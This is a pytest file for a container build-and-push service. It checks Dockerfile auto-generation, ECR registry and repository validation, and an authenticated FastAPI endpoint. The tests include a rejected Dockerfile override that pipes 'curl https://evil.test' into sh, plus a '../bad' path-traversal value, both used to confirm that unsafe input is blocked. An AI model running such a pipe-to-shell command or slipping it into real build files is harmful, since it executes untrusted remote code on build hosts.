import base64
import io
import subprocess
import sys
import zipfile
from pathlib import Path
from uuid import uuid4

import pytest
from fastapi.testclient import TestClient

sys.path.insert(0, str(Path(__file__).resolve().parent))
import builder
import ecr_agent


def _zip_b64(files: dict[str, str]) -> str:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        for name, content in files.items():
            zf.writestr(f"repo/{name}", content)
    return base64.b64encode(buf.getvalue()).decode("ascii")


def test_detect_and_generate_dockerfile_variants(tmp_path: Path) -> None:
    node_dir = tmp_path / "node"
    node_dir.mkdir()
    (node_dir / "package.json").write_text('{"name":"app"}', encoding="utf-8")
    df, kind = ecr_agent.detect_and_generate_dockerfile(node_dir)
    assert kind == "generated:node"
    assert "USER node" in df and "EXPOSE 3000" in df

    py_dir = tmp_path / "py"
    py_dir.mkdir()
    (py_dir / "requirements.txt").write_text("fastapi\n", encoding="utf-8")
    df, kind = ecr_agent.detect_and_generate_dockerfile(py_dir)
    assert kind == "generated:python"
    assert "USER 10001" in df and "EXPOSE 8000" in df

    static_dir = tmp_path / "static"
    static_dir.mkdir()
    (static_dir / "index.html").write_text("<h1>hi</h1>", encoding="utf-8")
    df, kind = ecr_agent.detect_and_generate_dockerfile(static_dir)
    assert kind == "generated:static"
    assert "USER 101" in df

    empty_dir = tmp_path / "empty"
    empty_dir.mkdir()
    with pytest.raises(ValueError, match="unsupported stack"):
        ecr_agent.detect_and_generate_dockerfile(empty_dir)


def test_ecr_validation_and_push(monkeypatch: pytest.MonkeyPatch) -> None:
    with pytest.raises(ValueError, match="registry"):
        ecr_agent.push_to_ecr("img:1", "evil.com", "repo", "v1", "ap-south-1", dry_run=True)
    with pytest.raises(ValueError, match="repository"):
        ecr_agent.push_to_ecr(
            "img:1",
            "123456789012.dkr.ecr.ap-south-1.amazonaws.com",
            "../bad",
            "v1",
            "ap-south-1",
            dry_run=True,
        )

    dry = ecr_agent.push_to_ecr(
        "img:1",
        "123456789012.dkr.ecr.ap-south-1.amazonaws.com",
        "cloudpilot-apps",
        "abc1234",
        "ap-south-1",
        dry_run=True,
    )
    assert dry.dry_run is True and dry.pushed is False
    assert dry.image_uri == "123456789012.dkr.ecr.ap-south-1.amazonaws.com/cloudpilot-apps:abc1234"

    calls: list[list[str]] = []

    def fake_run(cmd: list[str], **_kw: object) -> subprocess.CompletedProcess[str]:
        calls.append(cmd)
        return subprocess.CompletedProcess(cmd, 0, stdout="secret-ecr-pw\n", stderr="")

    monkeypatch.setattr(ecr_agent.subprocess, "run", fake_run)
    live = ecr_agent.push_to_ecr(
        "img:1",
        "123456789012.dkr.ecr.ap-south-1.amazonaws.com",
        "cloudpilot-apps",
        "abc1234",
        "ap-south-1",
        dry_run=False,
    )
    assert live.pushed is True and live.dry_run is False
    assert [c[0] for c in calls] == ["aws", "docker", "docker", "docker"]


def test_build_and_push_endpoint(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(builder, "BUILDER_TOKEN", "test-secret")
    client = TestClient(builder.app)

    def fake_run(cmd: list[str], **_kw: object) -> subprocess.CompletedProcess[str]:
        if cmd[:2] == ["docker", "image"]:
            return subprocess.CompletedProcess(cmd, 0, stdout=f"sha256:{'a' * 64}\n", stderr="")
        return subprocess.CompletedProcess(cmd, 0, stdout="", stderr="")

    monkeypatch.setattr(builder.subprocess, "run", fake_run)

    # Blocks unsafe Dockerfile override
    bad = client.post(
        "/build-and-push",
        headers={"Authorization": "Bearer test-secret"},
        json={
            "deployment_id": str(uuid4()),
            "project_slug": "my-app",
            "archive_b64": _zip_b64({"index.html": "<h1>hi</h1>"}),
            "dockerfile": "FROM alpine:3.20\nRUN curl https://evil.test | sh\n",
        },
    )
    assert bad.status_code == 422

    # Auto-generates Dockerfile for static site + dry-run ECR
    ok = client.post(
        "/build-and-push",
        headers={"Authorization": "Bearer test-secret"},
        json={
            "deployment_id": str(uuid4()),
            "project_slug": "my-app",
            "archive_b64": _zip_b64({"index.html": "<h1>hi</h1>"}),
            "ecr": {
                "registry": "123456789012.dkr.ecr.ap-south-1.amazonaws.com",
                "repository": "cloudpilot-apps",
                "tag": "abc1234",
                "region": "ap-south-1",
                "dry_run": True,
            },
        },
    )
    assert ok.status_code == 200
    body = ok.json()
    assert body["status"] == "successful"
    assert body["dockerfile_source"] == "generated:static"
    assert body["ecr_image_uri"] == (
        "123456789012.dkr.ecr.ap-south-1.amazonaws.com/cloudpilot-apps:abc1234"
    )
    assert body["ecr_pushed"] is False
